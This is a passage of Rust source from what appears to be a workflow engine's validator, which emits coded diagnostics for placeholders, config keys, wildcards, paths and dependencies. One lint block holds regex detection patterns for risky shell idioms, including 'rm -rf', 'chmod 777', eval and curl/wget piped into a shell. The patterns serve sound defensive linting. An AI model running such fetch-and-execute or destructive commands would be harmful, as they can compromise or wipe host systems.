                )
            } else {
                format!(
                    "references engine-reserved placeholder `{}` in {} where the engine never \
                     substitutes it — the execution-time placeholder gate fails the rule before \
                     it spawns unless `strict_placeholders` is disabled",
                    token, description
                )
            };
            diagnostics.push((
                Diagnostic {
                    severity: Severity::Error,
                    message,
                    rule: Some(rule.name.clone()),
                    code: "E024".to_string(),
                    suggestion: Some(fix.to_string()),
                    coercion_rule: None,
                },
                unconditional,
            ));
        }
    }
    diagnostics
}

/// The bare token name when `token` is a plain `{name}` (no `.`/`[`): only
/// those can be shadowed by a fan-out wildcard of the same name.
fn bare_engine_token_name(token: &str) -> Option<&str> {
    token
        .strip_prefix('{')
        .and_then(|rest| rest.strip_suffix('}'))
        .filter(|name| !name.contains(['[', '.']))
}

/// The table name when `token` is a `{values.<name>}` namespace reference
/// (issue #1477). The `values.` prefix is engine syntax, so unlike a bare
/// `{name}` it is never ambiguous with a shell literal.
fn values_namespace_token_name(token: &str) -> Option<&str> {
    token
        .strip_prefix("{values.")
        .and_then(|rest| rest.strip_suffix('}'))
        .filter(|name| !name.is_empty())
}

/// Bare engine placeholders the output-path gate rejects unconditionally.
/// The residual-wildcard check matches any bare identifier, so these are
/// never substituted in an output path and no `strict_placeholders` setting
/// can make the rule run (issue #1463 delta review item 4).
fn output_path_reserved_fix(token: &str) -> Option<&'static str> {
    matches!(
        token,
        "{log}"
            | "{memory}"
            | "{chunks}"
            | "{threads}"
            | "{effective_threads}"
            | "{effective_memory_mb}"
            | "{input}"
            | "{output}"
    )
    .then_some(
        "reserved placeholders are never substituted in output paths — use a concrete path \
         (or a declared wildcard such as `{sample}`)",
    )
}

/// Render an E024/E005-style diagnostic as `rule '<name>': <message> (<fix>)`.
fn diagnostic_finding(diagnostic: &Diagnostic) -> String {
    format!(
        "rule '{}': {} ({})",
        diagnostic.rule.as_deref().unwrap_or("<unknown>"),
        diagnostic.message,
        diagnostic.suggestion.as_deref().unwrap_or_default()
    )
}

/// Human-readable E024 findings for a whole workflow, shaped like
/// [`undefined_config_findings`] (`rule '<name>': <message> (<fix>)`). Shared
/// by the CLI `run`/`dry-run` plan-time gate and the web run-admission path
/// so every surface rejects the same workflow with the same words.
#[must_use]
pub fn reserved_placeholder_findings(config: &WorkflowConfig) -> Vec<String> {
    config
        .rules
        .iter()
        .flat_map(|rule| reserved_placeholder_refs(rule, config))
        .map(|diagnostic| diagnostic_finding(&diagnostic))
        .collect()
}

/// The subset of [`reserved_placeholder_findings`] that no execution switch
/// can soften (bare reserved tokens in output paths). The plan-time gate
/// fails on these even when `strict_placeholders` is disabled.
#[must_use]
pub fn unconditional_reserved_placeholder_findings(config: &WorkflowConfig) -> Vec<String> {
    config
        .rules
        .iter()
        .flat_map(|rule| reserved_placeholder_scan(rule, config))
        .filter_map(|(diagnostic, unconditional)| {
            unconditional.then_some(diagnostic_finding(&diagnostic))
        })
        .collect()
}

/// Deterministic repair for the mechanical E005 class: the draft references
/// `{config.X}` without declaring X. The model feedback loop CAN fix these,
/// but a paid generation round is a wasteful way to add a line — this pass
/// declares the missing keys (value = the key name, self-describing in
/// paths) directly under `[config]`. String-level insertion keeps the rest
/// of the artifact (formatting, comments) byte-identical. Returns the
/// (possibly unchanged) TOML plus human-readable fix notes.
///
/// Pure (no I/O, no model): surfaces inject this as the generation agent's
/// text fixer, before validation and before any model feedback round.
#[must_use]
pub fn fix_undefined_config_keys(toml: String) -> (String, Vec<String>) {
    let config: WorkflowConfig = match toml::from_str(&toml) {
        Ok(c) => c,
        Err(_) => return (toml, Vec::new()),
    };
    let mut missing: Vec<String> = Vec::new();
    for rule in &config.rules {
        for d in undefined_config_refs(rule, &config) {
            if d.code != "E005" {
                continue;
            }
            if let Some(start) = d.message.find('\'')
                && let Some(end) = d.message[start + 1..].find('\'')
            {
                let key = &d.message[start + 1..start + 1 + end];
                if !missing.iter().any(|k| k == key) {
                    missing.push(key.to_string());
                }
            }
        }
    }
    if missing.is_empty() {
        return (toml, Vec::new());
    }

    let mut fixed = toml;
    let insert_block: String = missing
        .iter()
        .map(|k| format!("{k} = \"{k}\""))
        .collect::<Vec<_>>()
        .join("\n");
    if let Some(pos) = fixed.find("[config]") {
        // Insert directly after the [config] header line.
        let after = pos + "[config]".len();
        fixed.insert_str(after, &format!("\n{insert_block}"));
    } else if let Some(pos) = fixed.find("[[rules]]") {
        // No [config] section at all: open one right before the first rule.
        fixed.insert_str(pos, &format!("[config]\n{insert_block}\n\n"));
    } else {
        return (fixed, Vec::new());
    }
    let notes = missing
        .iter()
        .map(|k| format!("declared missing config key '{k}' (value defaults to the key name)"))
        .collect();
    (fixed, notes)
}

pub fn validate_format(config: &WorkflowConfig) -> ValidationResult {
    let mut diagnostics = Vec::new();

    // E001: Workflow name is required
    if config.workflow.name.is_empty() {
        diagnostics.push(Diagnostic {
            severity: Severity::Error,
            message: "workflow name cannot be empty".to_string(),
            rule: None,
            code: "E001".to_string(),
            suggestion: Some("add a non-empty name to the [workflow] section".to_string()),
            coercion_rule: None,
        });
    }

    // Validate each rule
    for rule in &config.rules {
        // E002: Rule validation
        if let Err(e) = rule.validate() {
            let (msg, sugg) = match e {
                crate::error::OxoFlowError::Validation {
                    message,
                    suggestion,
                    ..
                } => (message, suggestion),
                _ => (e.to_string(), None),
            };
            diagnostics.push(Diagnostic {
                severity: Severity::Error,
                message: msg,
                rule: Some(rule.name.clone()),
                code: "E002".to_string(),
                suggestion: sugg,
                coercion_rule: None,
            });
        }

        // E022 (issue #1040): a rule with no runnable command — the shell is
        // missing/empty/whitespace-only and no non-empty script is declared.
        // An empty `shell = ""` (what `import` used to emit when it dropped a
        // Nextflow `script:` block) passes E002 because the field is `Some`,
        // then silently skips at run time. `transform` rules are exempt: their
        // command lives in `transform.map`/`transform.combine`, and E002
        // already treats them as command-bearing.
        let has_non_empty_shell = rule
            .shell
            .as_deref()
            .is_some_and(|shell| !shell.trim().is_empty());
        let has_non_empty_script = rule
            .script
            .as_deref()
            .is_some_and(|script| !script.trim().is_empty());
        let e002_covers = !rule.output.is_empty()
            && rule.shell.is_none()
            && rule.script.is_none()
            && rule.transform.is_none();
        if !has_non_empty_shell && !has_non_empty_script && rule.transform.is_none() && !e002_covers
        {
            diagnostics.push(Diagnostic {
                severity: Severity::Error,
                message: format!(
                    "rule '{}' has no runnable command: shell is missing or empty and no script is declared",
                    rule.name
                ),
                rule: Some(rule.name.clone()),
                code: "E022".to_string(),
                suggestion: Some(
                    "add a non-empty shell or script — imported Nextflow processes need their `script:` block captured"
                        .to_string(),
                ),
                coercion_rule: None,
            });
        }

        // E003: Wildcard consistency - output wildcards must appear in inputs
        // Exception: scatter rules use scatter variables, not input wildcards
        // Exception: pairs rules use {pair_id}, {experiment}, {control} wildcards
        // Exception: sample_groups rules use {group}, {sample} wildcards
        // Exception: input_groups rules bind the pattern wildcards AND the
        // `group_by` key — `group_by = "meta.<column>"` binds the column
        // name like a scatter variable (issue #227 items 3-4).
        let mut input_wildcards: Vec<String> =
            crate::wildcard::extract_wildcards_from_patterns(&rule.input.to_vec());
        for ig in &rule.input_groups {
            for wc in crate::wildcard::extract_wildcards(&ig.pattern) {
                if !input_wildcards.contains(&wc) {
                    input_wildcards.push(wc);
                }
            }
            if let Some(column) = ig.group_by.strip_prefix("meta.")
                && !column.is_empty()
                && !input_wildcards.contains(&column.to_string())
            {
                input_wildcards.push(column.to_string());
            }
        }
        let output_wildcards =
            crate::wildcard::extract_wildcards_from_patterns(&rule.output.to_vec());

        // Get scatter variable if present - scatter variables are exempt from E003
        let scatter_var = rule.scatter.as_ref().map(|s| s.variable.as_str());

        // Pair/group exemption sets derive from the SAME shared vocabulary
        // expand.rs binds on (#530): the old hardcoded three-name lists
        // rejected legal workflows like
        // `output = ["qc/{experiment_type}/{pair_id}.html"]` with a
        // metadata-column wildcard, while the engine expanded it fine.
        let pair_wildcards: Vec<String> = if config.pairs.is_empty() {
            Vec::new()
        } else {
            config.pair_fanout_wildcards()
        };
        let group_wildcards: Vec<String> = if config.sample_groups.is_empty() {
            Vec::new()
        } else {
            config.group_fanout_wildcards()
        };

        // [[values]] tables declare parameter wildcards — these fan rules
        // out from the table, so they legitimately appear in outputs and
        // shells WITHOUT any input counterpart (the documented
        // "for each assembler" pattern).
        let value_wildcards: Vec<&str> = config.values.iter().map(|v| v.name.as_str()).collect();

        for wc in &output_wildcards {
            // Skip validation for scatter variable wildcards
            if scatter_var == Some(wc.as_str()) {
                continue;
            }
            // Skip validation for pair wildcards when pairs are defined
            if pair_wildcards.iter().any(|p| p == wc) {
                continue;
            }
            // Skip validation for sample group wildcards when sample_groups are defined
            if group_wildcards.iter().any(|g| g == wc) {
                continue;
            }
            // Skip validation for [[values]]-declared parameter wildcards
            if value_wildcards.contains(&wc.as_str()) {
                continue;
            }
            // Skip validation for transform split variables (prefixed with _)
            if wc.starts_with('_') {
                continue;
            }
            if !input_wildcards.contains(wc) && !rule.input.is_empty() {
                diagnostics.push(Diagnostic {
                    severity: Severity::Error,
                    message: format!("wildcard '{{{}}}' appears in output but not in input", wc),
                    rule: Some(rule.name.clone()),
                    code: "E003".to_string(),
                    suggestion: Some(format!("add '{{{{{}}}}}' to the rule's input patterns", wc)),
                    coercion_rule: None,
                });
            }
        }

        // E004: Memory format validation (check both rule.memory and rule.resources.memory)
        if let Some(ref mem) = rule.memory
            && crate::scheduler::parse_memory_mb(mem).is_none()
        {
            diagnostics.push(Diagnostic {
                severity: Severity::Error,
                message: format!("invalid memory specification: '{}'", mem),
                rule: Some(rule.name.clone()),
                code: "E004".to_string(),
                suggestion: Some(
                    "use a valid format like \"8G\", \"16384M\", or \"1T\"".to_string(),
                ),
                coercion_rule: None,
            });
        }
        // Also check resources.memory
        if let Some(ref mem) = rule.resources.memory
            && crate::scheduler::parse_memory_mb(mem).is_none()
        {
            diagnostics.push(Diagnostic {
                severity: Severity::Error,
                message: format!("invalid memory specification in resources: '{}'", mem),
                rule: Some(rule.name.clone()),
                code: "E004".to_string(),
                suggestion: Some(
                    "use a valid format like \"8G\", \"16384M\", or \"1T\"".to_string(),
                ),
                coercion_rule: None,
            });
        }

        // E005: Undefined config variable references — shared with the
        // run/dry-run pre-execution gate (issue #142 H1), so validate and
        // run cannot drift on what counts as defined.
        diagnostics.extend(undefined_config_refs(rule, config));

        // E024 (issue #1463 F1): a reserved engine placeholder the rule
        // declares no value for — statically decidable, and a guaranteed
        // execution-time failure (the same detector the run/dry-run
        // plan-time gate uses, so the surfaces cannot disagree).
        diagnostics.extend(reserved_placeholder_refs(rule, config));

        // E016: shell-unsafe characters in the environment spec. Every
        // environment field is interpolated into a rendered shell line, so
        // a metacharacter in e.g. `environment.docker` would execute on
        // the host. Path fields keep `~`/`$VAR`/`{config.*}` semantics and
        // only reject the hard injection set — see
        // `EnvironmentSpec::shell_risk` for the two-tier rules.
        if let Some((field, ch)) = rule.environment.shell_risk() {
            diagnostics.push(Diagnostic {
                severity: Severity::Error,
                message: format!(
                    "environment.{field} contains shell-unsafe character {ch:?}: '{}'",
                    environment_field_value(&rule.environment, field),
                ),
                rule: Some(rule.name.clone()),
                code: "E016".to_string(),
                suggestion: Some(format!(
                    "remove shell metacharacters from environment.{field} — image refs and \
                     module names may only contain [A-Za-z0-9._:/@-]"
                )),
                coercion_rule: None,
            });
        }

        // W028: unqualified docker image reference. A bare name is not an
        // error — docker re-resolves it against docker.io and the engine
        // adds a single quay.io/biocontainers fallback — but reproducibility
        // and mirror behavior depend on the full reference, so say so.
        if let Some(spec) = &rule.environment.docker
            && crate::environment::is_unqualified_image_spec(spec)
        {
            diagnostics.push(Diagnostic {
                severity: Severity::Warning,
                message: format!(
                    "environment.docker '{spec}' is not fully qualified — resolves against \
                     docker.io with one quay.io/biocontainers fallback retry"
                ),
                rule: Some(rule.name.clone()),
                code: "W028".to_string(),
                suggestion: Some(
                    "use the fully qualified reference (registry/name:tag) for reproducible pulls"
                        .to_string(),
                ),
                coercion_rule: None,
            });
        }
    }

    // E013: checkpoint rule without a re-entry manifest (issue #78 P3).
    // A warning, not an error: `checkpoint = true` predates the manifest
    // field (v0.11), so erroring here would break every pre-v0.12 workflow
    // at upgrade. The run itself fails loudly for the missing manifest, so
    // nothing executes silently.
    for rule in &config.rules {
        if rule.checkpoint && rule.checkpoint_manifest.is_none() {
            diagnostics.push(Diagnostic {
                severity: Severity::Warning,
                message: "checkpoint rule must declare checkpoint_manifest — the TOML file it writes at runtime to declare new re-entry values".to_string(),
                rule: Some(rule.name.clone()),
                code: "E013".to_string(),
                suggestion: Some(
                    "add `checkpoint_manifest = \"discover.toml\"` (the rule must write [reentry] sample = [...] to that file), or remove checkpoint = true".to_string(),
                ),
                coercion_rule: None,
            });
        }
    }

    // E014: checkpoint rule parameterized by sample/group/pair wildcards
    // (bounded re-entry: checkpoint rules never re-expand themselves)
    for rule in &config.rules {
        // #529: the fan-out trigger set is input/output/shell/when/
        // output_pattern (plus script/log for completeness) — a checkpoint
        // rule whose only wildcard reference sits in `when` or the
        // output_pattern escaped E014 and re-expanded unboundedly.
        let text = format!(
            "{} {} {} {} {} {} {}",
            rule.shell.as_deref().unwrap_or(""),
            rule.script.as_deref().unwrap_or(""),
            rule.input.to_vec().join(" "),
            rule.output.to_vec().join(" "),
            rule.when.as_deref().unwrap_or(""),
            rule.output_pattern.as_deref().unwrap_or(""),
            [rule.log.as_deref(), rule.benchmark.as_deref(),]
                .into_iter()
                .flatten()
                .collect::<Vec<_>>()
                .join(" ")
        );
        let sample_wildcard = text.contains("{sample}") || text.contains("{group}");
        // Pair-driven re-entry (issue #80 item 3) is bounded the same way:
        // a checkpoint rule parameterized by pair values would re-expand
        // itself when new pairs arrive.
        let pair_wildcard = text.contains("{pair_id}")
            || text.contains("{experiment}")
            || text.contains("{tumor}")
            || text.contains("{control}")
            || text.contains("{normal}")
            || text.contains("{experiment_type}")
            || text.contains("{tumor_type}");
        if rule.checkpoint && (sample_wildcard || pair_wildcard) {
            diagnostics.push(Diagnostic {
                severity: Severity::Error,
                message: "checkpoint rule cannot be parameterized by {sample}/{group}/{pair_id} — re-entry re-expansion is bounded to non-checkpoint rules".to_string(),
                rule: Some(rule.name.clone()),
                code: "E014".to_string(),
                suggestion: Some(
                    "move the wildcard into a downstream rule; the checkpoint rule itself runs once per round-0 plan".to_string(),
                ),
                coercion_rule: None,
            });
        }
    }

    // E007: depends_on references non-existent rules
    let rule_names: std::collections::HashSet<&str> =
        config.rules.iter().map(|r| r.name.as_str()).collect();
    for rule in &config.rules {
        for dep in &rule.depends_on {
            // A self-dependency is invisible to E006: the DAG builder drops
            // self-edges (directory write-back patterns rely on that), so it
            // must be flagged directly here.
            if dep == &rule.name {
                diagnostics.push(Diagnostic {
                    severity: Severity::Error,
                    message: format!("rule '{}' depends on itself", rule.name),
                    rule: Some(rule.name.clone()),
                    code: "E006".to_string(),
                    suggestion: Some(format!(
                        "remove '{}' from its own depends_on list",
                        rule.name
                    )),
                    coercion_rule: None,
                });
            }
            if !rule_names.contains(dep.as_str()) {
                diagnostics.push(Diagnostic {
                    severity: Severity::Error,
                    message: format!("depends_on references non-existent rule '{}'", dep),
                    rule: Some(rule.name.clone()),
                    code: "E007".to_string(),
                    suggestion: Some(format!(
                        "ensure rule '{}' is defined in the workflow or remove it from depends_on",
                        dep
                    )),
                    coercion_rule: None,
                });
            }
        }
    }

    // E008: extends references non-existent rule
    for rule in &config.rules {
        if let Some(ref base) = rule.extends
            && !rule_names.contains(base.as_str())
        {
            diagnostics.push(Diagnostic {
                severity: Severity::Error,
                message: format!("extends references non-existent rule '{}'", base),
                rule: Some(rule.name.clone()),
                code: "E008".to_string(),
                suggestion: Some(format!("ensure rule '{}' is defined in the workflow", base)),
                coercion_rule: None,
            });
        }
    }

    // E010: Check for undefined env_group references
    for rule in &config.rules {
        if let Some(ref group_name) = rule.env_group
            && !config.env_groups.contains_key(group_name)
        {
            diagnostics.push(Diagnostic {
                severity: Severity::Error,
                message: format!(
                    "Rule '{}' references undefined env_group '{}'",
                    rule.name, group_name
                ),
                rule: Some(rule.name.clone()),
                code: "E010".to_string(),
                suggestion: Some(format!(
                    "Define [env_groups.{}] or remove env_group from rule",
                    group_name
                )),
                coercion_rule: None,
            });
        }
    }

    // E011 + W023: Shell command security checks (dangerous patterns detected at lint time)
    {
        static WARNING_PATTERNS: LazyLock<Vec<(Regex, &str)>> = LazyLock::new(|| {
            let patterns: &[(&str, &str)] = &[
                (r"\$\([^)]*\)", "command substitution via $()"),
                (r"`[^`]*`", "command substitution via backticks"),
                (
                    r"rm\s+-rf\s",
                    "recursive force removal (may be legitimate in bioinformatics)",
                ),
                (r"chmod\s+777\b", "world-writable permission change"),
                (r"\beval\s+", "eval usage"),
                (
                    r"(?:wget|curl).*?(?:\||&&).*?(?:sh|bash)",
                    "remote fetch with shell execution",
                ),
            ];
            patterns
                .iter()
                .filter_map(|(re, desc)| Regex::new(re).ok().map(|r| (r, *desc)))
                .collect()
        });

        for rule in &config.rules {
            // Collect all shell commands to check
            let mut commands: Vec<(&str, &str)> = Vec::new(); // (command, source_label)
            if let Some(ref shell) = rule.shell {
                commands.push((shell, "shell"));
            }
            if let Some(ref pre) = rule.pre_exec {
                commands.push((pre, "pre_exec"));
            }
            if let Some(ref on_ok) = rule.on_success {
                commands.push((on_ok, "on_success"));
            }
            if let Some(ref on_fail) = rule.on_failure {
                commands.push((on_fail, "on_failure"));
            }

            for (cmd, source) in &commands {
                // Blocking patterns → E011 Error
                if let Some((category, description)) = shell_blocking_pattern(cmd) {
                    diagnostics.push(Diagnostic {
                        severity: Severity::Error,
                        message: format!(
                            "{} command in rule '{}' matches dangerous pattern [{}]: {}",
                            source, rule.name, category, description
                        ),
                        rule: Some(rule.name.clone()),
                        code: "E011".to_string(),
                        suggestion: Some(
                            "remove dangerous shell constructs or use a script file instead"
                                .to_string(),
                        ),
                        coercion_rule: None,
                    });
                }

                // Warning patterns → W023, aggregated per command source
                // (issue #375 D5): a staging-heavy bioinformatics rule
                // legitimately trips several idioms at once ($() for
                // version capture, backticks, rm -rf for staging cleanup)
                // and one diagnostic per pattern flooded the report — 70
                // W023s on a 27-rule pipeline port. One diagnostic per
                // source, listing the matched idioms, keeps the signal
                // (single-report precedent: the W021 script-edge pass).
                let mut matched: Vec<&str> = Vec::new();
                for (re, description) in WARNING_PATTERNS.iter() {
                    if re.is_match(cmd) {
                        matched.push(description);
                    }
                }
                if !matched.is_empty() {
                    diagnostics.push(Diagnostic {
                        severity: Severity::Warning,
                        message: format!(
                            "{} command in rule '{}' uses flagged shell idioms: {}",
                            source,
                            rule.name,
                            matched.join("; ")
                        ),
                        rule: Some(rule.name.clone()),
                        code: "W023".to_string(),
                        suggestion: Some(
                            "common in bioinformatics scripts; verify this is intentional"
                                .to_string(),
                        ),
                        coercion_rule: None,
                    });
                }
            }
        }
    }

    // E009 + W020: Path safety + input existence validation
    for rule in &config.rules {
        // A rule whose `when` evaluates false under the current config can
        // never run in this configuration — its inputs existing locally is
        // irrelevant, and requiring it makes validate non-portable for
        // pipelines that reference environment-specific bundles behind
        // when gates (issue #493 regression: #478's config expansion
        // exposed gated rules' absolute inputs to E010). Same stance as
        // the scientific preflight (issue #263). Conditions referencing
        // engine wildcards cannot resolve plan-time and evaluate
        // conservatively true, keeping the check for genuinely runnable
        // rules. Path-safety lints (E009/W017/W018) below stay active:
        // they lint the declared text, not the machine state.
        let rule_gated_off = rule.when.as_deref().is_some_and(|when| {
            !crate::executor::process::evaluate_condition_with_wildcards_and_base_dir(
                when,
                &config.config,
                &std::collections::HashMap::new(),
                config.base_dir(),
            )
        });
        // A scatter rule that fans out over zero values produces zero
        // instances — it can never run, so its inputs existing locally is
        // irrelevant (issue #616, same stance as the `when` gate above).
        // Values-resolution semantics live in the shared predicate
        // (config `scatter_fan_out_is_empty`): an unresolvable
        // `values_from` is NOT empty — validate keeps the existence check
        // so a typo surfaces instead of silently passing.
        let rule_scatter_empty = config.scatter_fan_out_is_empty(rule);
        // Check for path traversal (..) in inputs
        for input in &rule.input {
            // W020: Warn about non-existent concrete input files (non-wildcard, non-generated)
            // E010: Error only for absolute paths that don't exist (unambiguous failure)
            // `{config.*}` resolves first (issue #467): a config-routed
            // input is a real path at run time and must be
            // existence-checked, and a concrete input produced under a
            // config-routed output template must not be flagged missing.
            // `{sample}`-style engine wildcards stay unexpanded and keep
            // the input skipped. The E009/W017/W018 traversal checks below
            // deliberately stay on the RAW template: expanding there would
            // flood legitimate absolute reference configs with W017 noise.
            let is_dir_pattern = matches!(&rule.input, crate::rule::FilePatterns::Dir { .. });
            let expanded_input = expand_config_vars_in_path(input, &config.config);
            let is_concrete = !expanded_input.contains('{')
                && !expanded_input.contains('*')
                && !expanded_input.contains('?')
                && !expanded_input.contains("..")
                && !is_dir_pattern;
            if is_concrete
                && !rule_gated_off
                && !rule_scatter_empty
                && !std::path::Path::new(&expanded_input).exists()
            {
                // Check if this file would be generated by an upstream rule
                // — outputs expand with the same map so a concrete input
                // matches its config-routed producer template.
                let generated_by_upstream = config.rules.iter().any(|r| {
                    r.output
                        .iter()
                        .any(|o| expand_config_vars_in_path(o, &config.config) == expanded_input)
                });
                if !generated_by_upstream {
                    let is_absolute = expanded_input.starts_with('/');
                    // Optional rules treat missing inputs as warnings, not errors
                    let severity = if rule.optional.is_optional() {
                        Severity::Warning
                    } else if is_absolute {
                        Severity::Error
                    } else {
                        Severity::Warning
                    };
                    diagnostics.push(Diagnostic {
                        severity,
                        message: format!("input file '{}' does not exist", expanded_input),
                        rule: Some(rule.name.clone()),
                        code: if severity == Severity::Error {
                            "E010".to_string()
                        } else {
                            "W020".to_string()
                        },
                        suggestion: Some(
                            if rule.optional.is_optional() {
                                "this rule is optional — missing input will cause it to be skipped at execution time"
                            } else if is_absolute {
                                "verify the absolute file path; this file must exist before workflow execution"
                            } else {
                                "verify the file path relative to the workflow directory or ensure it is generated upstream"
                            }
                            .to_string(),
                        ),
                        coercion_rule: None,
                    });
                }
            }
            if input.contains("..") {
                diagnostics.push(Diagnostic {
                    severity: Severity::Error,
                    message: format!(
                        "input path '{}' contains '..' which may escape the working directory",
                        input
                    ),
                    rule: Some(rule.name.clone()),
                    code: "E009".to_string(),
                    suggestion: Some(
                        "avoid using '..' in input paths; define the external directory in [config] and reference it as {{config.name}}"
                            .to_string(),
                    ),
                    coercion_rule: None,
                });
            }
            // Check for absolute paths
            if input.starts_with('/') {
                diagnostics.push(Diagnostic {
                    severity: Severity::Warning,
                    message: format!("input path '{}' is an absolute path", input),
                    rule: Some(rule.name.clone()),
                    code: "W017".to_string(),
                    suggestion: Some(
                        "use relative paths within the workflow directory".to_string(),
                    ),
                    coercion_rule: None,
                });
            }
            // Check for home directory references
            if input.starts_with('~') {
                diagnostics.push(Diagnostic {
                    severity: Severity::Warning,
                    message: format!("input path '{}' references home directory", input),
                    rule: Some(rule.name.clone()),
                    code: "W018".to_string(),
                    suggestion: Some(
                        "use relative paths within the workflow directory".to_string(),
                    ),
                    coercion_rule: None,
                });
            }
        }

        // Check for path traversal (..) in outputs
        for output in &rule.output {
            if output.contains("..") {
                diagnostics.push(Diagnostic {
                    severity: Severity::Error,
                    message: format!(
                        "output path '{}' contains '..' which may escape the working directory",
                        output
                    ),
                    rule: Some(rule.name.clone()),
                    code: "E009".to_string(),
                    suggestion: Some(
                        "avoid using '..' in output paths; keep all outputs within the workflow directory"
                            .to_string(),
                    ),
                    coercion_rule: None,
                });
            }
            // Check for absolute paths
            if output.starts_with('/') {
                diagnostics.push(Diagnostic {
                    severity: Severity::Warning,
                    message: format!("output path '{}' is an absolute path", output),
                    rule: Some(rule.name.clone()),
                    code: "W017".to_string(),
                    suggestion: Some(
                        "use relative paths within the workflow directory".to_string(),
                    ),
                    coercion_rule: None,
                });
            }
            // Check for home directory references
            if output.starts_with('~') {
                diagnostics.push(Diagnostic {
                    severity: Severity::Warning,
                    message: format!("output path '{}' references home directory", output),
                    rule: Some(rule.name.clone()),
                    code: "W018".to_string(),
                    suggestion: Some(
                        "use relative paths within the workflow directory".to_string(),
                    ),
                    coercion_rule: None,
                });
            }
        }
    }

    // E006: DAG cycle detection — built with the parsed config values so
    // config-routed templates infer the edges execution would (an
    // empty-config build silently missed cycles routed through
    // `{config.*}` outputs, issue #466).
    match WorkflowDag::from_rules_with_config(&config.rules, &config.config_placeholder_values()) {
        Ok(dag) => {
            if !config.types.is_empty() || config.rules.iter().any(|rule| rule.types.is_some()) {
                for td in crate::types::check_workflow_types(config, &dag) {
                    // Unverifiable edges (TYPE-008/009/010) are advisory: the
                    // contract could not be checked, not proven violated, so
                    // they surface as warnings and never fail validation.
                    let severity = if crate::types::is_advisory_type_code(&td.violation.code) {
                        Severity::Warning
                    } else {
                        Severity::Error
                    };
                    diagnostics.push(Diagnostic {
                        severity,
                        message: format!(
                            "upstream rule '{}' ({} -> {}): {}",
                            td.producer_rule,
                            td.producer_channel,
                            td.consumer_channel,
                            td.violation.message
                        ),
                        rule: Some(td.consumer_rule),
                        code: td.violation.code,
                        suggestion: td.violation.suggestion,
                        coercion_rule: td.violation.coercion_rule,
                    });
                }
            }
        }
        Err(e) => {
            diagnostics.push(Diagnostic {
                severity: Severity::Error,
                message: format!("DAG error: {}", e),
                rule: None,
                code: "E006".to_string(),
                suggestion: Some("check for circular dependencies between rules".to_string()),
                coercion_rule: None,
            });
        }
    }

    // E020: `[wildcard_constraints]` entries must compile as regexes.
    // The constraints are consumed only at expansion/projection time
    // (`compiled_wildcard_constraints`), so an invalid pattern like
    // `[z-a]+` used to pass validate/dry-run/lint and surfaced only at
    // run time as a generic failure. Compilation routes through the SAME
    // shared helper the engine uses (`compile_wildcard_constraint_map`),
    // so the validate-time error text is byte-identical to the run-time
    // one — reuse, never retype.
    if let Err(e) = crate::wildcard::compile_wildcard_constraint_map(&config.wildcard_constraints) {
        let crate::error::OxoFlowError::Wildcard { message, .. } = e else {
            unreachable!("compile_wildcard_constraint_map only raises OxoFlowError::Wildcard")
        };
        diagnostics.push(Diagnostic {
            severity: Severity::Error,
            message,
            rule: None,
            code: "E020".to_string(),
            suggestion: Some(
                "fix the regex in [wildcard_constraints] — patterns must be valid Rust regex syntax (see https://docs.rs/regex); a constraint that fails to compile blocks every fan-out that reads the wildcard".to_string(),
            ),
            coercion_rule: None,
        });
    }

    // E021: input/output patterns must not carry Snakemake-style inline
    // wildcard constraints (`{sample:[A-Z]+}`). The engine's wildcard
    // grammar is `\{(\w+)\}` only, so a `:`-carrying group is never bound —
    // it stays literal brace text and the tool fails on a path that looks
    // valid. Constraints belong in `[wildcard_constraints]`.
    for rule in &config.rules {
        let mut offenders: Vec<&String> = Vec::new();
        offenders.extend(
            rule.input
                .iter()
                .filter(|p| INLINE_WILDCARD_CONSTRAINT_RE.is_match(p)),
        );
        offenders.extend(
            rule.output
                .iter()
                .filter(|p| INLINE_WILDCARD_CONSTRAINT_RE.is_match(p)),
        );
        if let Some(pattern) = rule.output_pattern.as_ref()
            && INLINE_WILDCARD_CONSTRAINT_RE.is_match(pattern)
        {
            offenders.push(pattern);
        }
        for pattern in offenders {
            let wildcard = INLINE_WILDCARD_CONSTRAINT_RE
                .captures(pattern)
                .and_then(|c| c.get(1))
                .map(|m| m.as_str())
                .unwrap_or("?");
            diagnostics.push(Diagnostic {
                severity: Severity::Error,
                message: format!(
                    "rule '{}' uses inline wildcard constraint syntax in pattern '{}' — the engine's wildcard grammar is '{{name}}' only and '{}' will stay literal brace text instead of being expanded",
                    rule.name, pattern, wildcard
                ),
                rule: Some(rule.name.clone()),
                code: "E021".to_string(),
                suggestion: Some(
                    "move the constraint to the [wildcard_constraints] section as `name = \"regex\"` and keep the pattern as a plain '{name}' wildcard".to_string(),
                ),
                coercion_rule: None,
            });
        }
    }

    // E023 (issue #1153 WF-02): statically degenerate fan-out domains must
    // fail the first gate, not just expansion. The old behavior let
    // `validate` exit 0 for an empty scatter domain, a zero/negative/
    // non-integer `transform.split.n`, an empty `split.by`, and an empty
    // `[[sample_groups]]` samples list — the workflow then either planned
    // zero instances or planned literal placeholders. Every branch below is
    // statically decidable from the document (data-dependent zero-match
    // sources stay plan-time errors in `expand_wildcards`).
    for rule in &config.rules {
        if let Some(scatter) = &rule.scatter {
            if scatter.variable.trim().is_empty() {
                diagnostics.push(Diagnostic {
                    severity: Severity::Error,
                    message: format!(
                        "scatter rule '{}' declares an empty scatter variable — the value \
                         domain has no binding name",
                        rule.name
                    ),
                    rule: Some(rule.name.clone()),
                    code: "E023".to_string(),
                    suggestion: Some(
                        "set scatter.variable to the placeholder name to bind (e.g. \
                         variable = \"chunk\")"
                            .to_string(),
                    ),
                    coercion_rule: None,
                });
            } else if config.scatter_fan_out_is_empty(rule) {
                let variable = &scatter.variable;
                diagnostics.push(Diagnostic {
                    severity: Severity::Error,
                    message: format!(
                        "scatter rule '{}' has an empty value domain for '{}' — the rule \
                         would expand to zero instances and silently remove this analysis \
                         branch",
                        rule.name, variable
                    ),
                    rule: Some(rule.name.clone()),
                    code: "E023".to_string(),
                    suggestion: Some(
                        "define at least one value in scatter.values or ensure \
                         scatter.values_from resolves to a non-empty list; an empty domain \
                         would silently remove this analysis branch"
                            .to_string(),
                    ),
                    coercion_rule: None,
                });
            }
        }
        if let Some(transform) = &rule.transform {
            let split = &transform.split;
            if split.by.trim().is_empty() {
                diagnostics.push(Diagnostic {
                    severity: Severity::Error,
                    message: format!(
                        "transform rule '{}' declares an empty split.by — the split \
                         variable has no name, so generated map/combine rules cannot \
                         bind any {{placeholder}}",
                        rule.name
                    ),
                    rule: Some(rule.name.clone()),
                    code: "E023".to_string(),
                    suggestion: Some(
                        "set split.by to the variable name to substitute (e.g. \
